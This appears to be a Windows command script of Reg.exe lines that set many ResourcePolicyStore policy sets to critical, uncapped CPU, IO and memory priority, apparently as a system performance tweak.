Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\TaskCompletionHighPriority" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiComposer" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiComposer" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiComposer" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiComposer" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiComposer" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiComposer" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiDebugModeForeground" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiDebugModeForeground" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiDebugModeForeground" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiDebugModeForeground" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiDebugModeForeground" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiDebugModeForeground" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiForegroundDNK" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiForegroundDNK" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiForegroundDNK" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiForegroundDNK" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiForegroundDNK" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiForegroundDNK" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiFrozen" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiFrozen" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiFrozen" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiFrozen" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiFrozen" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiFrozen" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiFrozenDNCS" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiFrozenDNCS" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiFrozenDNCS" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiFrozenDNCS" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiFrozenDNCS" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiFrozenDNCS" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiFrozenDNK" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiFrozenDNK" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiFrozenDNK" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiFrozenDNK" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiFrozenDNK" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiFrozenDNK" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiFrozenHighPriority" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiFrozenHighPriority" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiFrozenHighPriority" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiFrozenHighPriority" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiFrozenHighPriority" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiFrozenHighPriority" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiLockScreen" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiLockScreen" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiLockScreen" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiLockScreen" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiLockScreen" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiLockScreen" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiModernForeground" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiModernForeground" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiModernForeground" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiModernForeground" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiModernForeground" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiModernForeground" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiModernForegroundExtended" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiModernForegroundExtended" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiModernForegroundExtended" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiModernForegroundExtended" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiModernForegroundExtended" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiModernForegroundExtended" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiModernForegroundLarge" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiModernForegroundLarge" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiModernForegroundLarge" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiModernForegroundLarge" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiModernForegroundLarge" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiModernForegroundLarge" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiOverlay" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiOverlay" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiOverlay" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiOverlay" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiOverlay" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiOverlay" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiPaused" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiPaused" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiPaused" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiPaused" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiPaused" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiPaused" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiPausedDNK" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiPausedDNK" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiPausedDNK" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiPausedDNK" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiPausedDNK" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiPausedDNK" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiPausedHighPriority" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiPausedHighPriority" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiPausedHighPriority" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiPausedHighPriority" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiPausedHighPriority" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiPausedHighPriority" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiPausing" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiPausing" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiPausing" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiPausing" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiPausing" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiPausing" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiPausingLowPriority" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiPausingLowPriority" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiPausingLowPriority" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiPausingLowPriority" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiPausingLowPriority" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiPausingLowPriority" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiShellCustom1" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiShellCustom1" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiShellCustom1" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiShellCustom1" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiShellCustom1" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiShellCustom1" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiShellCustom2" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiShellCustom2" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiShellCustom2" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiShellCustom2" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiShellCustom2" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiShellCustom2" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiShellCustom3" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiShellCustom3" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiShellCustom3" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiShellCustom3" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiShellCustom3" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiShellCustom3" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiShellCustom4" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiShellCustom4" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiShellCustom4" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiShellCustom4" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiShellCustom4" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\UiShellCustom4" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\VideoTranscoding" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\VideoTranscoding" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\VideoTranscoding" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\VideoTranscoding" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\VideoTranscoding" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\VideoTranscoding" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\VoipActiveCallBackground" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\VoipActiveCallBackground" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\VoipActiveCallBackground" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\VoipActiveCallBackground" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\VoipActiveCallBackground" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\VoipActiveCallBackground" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\VoipActiveCallBackgroundPriority" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\VoipActiveCallBackgroundPriority" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\VoipActiveCallBackgroundPriority" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\VoipActiveCallBackgroundPriority" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\VoipActiveCallBackgroundPriority" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\VoipActiveCallBackgroundPriority" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\VoipActiveCallForeground" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\VoipActiveCallForeground" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\VoipActiveCallForeground" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\VoipActiveCallForeground" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\VoipActiveCallForeground" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\VoipActiveCallForeground" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\VoipForegroundWorker" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\VoipForegroundWorker" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\VoipForegroundWorker" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\VoipForegroundWorker" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\VoipForegroundWorker" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\VoipForegroundWorker" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\VoipSuspendedBackground" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\VoipSuspendedBackground" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\VoipSuspendedBackground" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\VoipSuspendedBackground" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\VoipSuspendedBackground" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\VoipSuspendedBackground" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\VoipWorker" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\VoipWorker" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\VoipWorker" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\VoipWorker" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\VoipWorker" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\VoipWorker" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\Vpn" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\Vpn" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\Vpn" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\Vpn" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\Vpn" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\Vpn" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\WebAuthSignIn" /v "CPU" /t REG_SZ /d "UnmanagedAboveNormal" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\WebAuthSignIn" /v "ExternalResources" /t REG_SZ /d "ResourceIntensive" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\WebAuthSignIn" /v "Flags" /t REG_SZ /d "Foreground" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\WebAuthSignIn" /v "Importance" /t REG_SZ /d "Critical" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\WebAuthSignIn" /v "IO" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\PolicySets\WebAuthSignIn" /v "Memory" /t REG_SZ /d "NoCap" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\CPU\UnmanagedHighPriority" /v "CapPercentage" /t REG_DWORD /d "100" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\CPU\UnmanagedHighPriority" /v "PriorityClass" /t REG_DWORD /d "128" /f
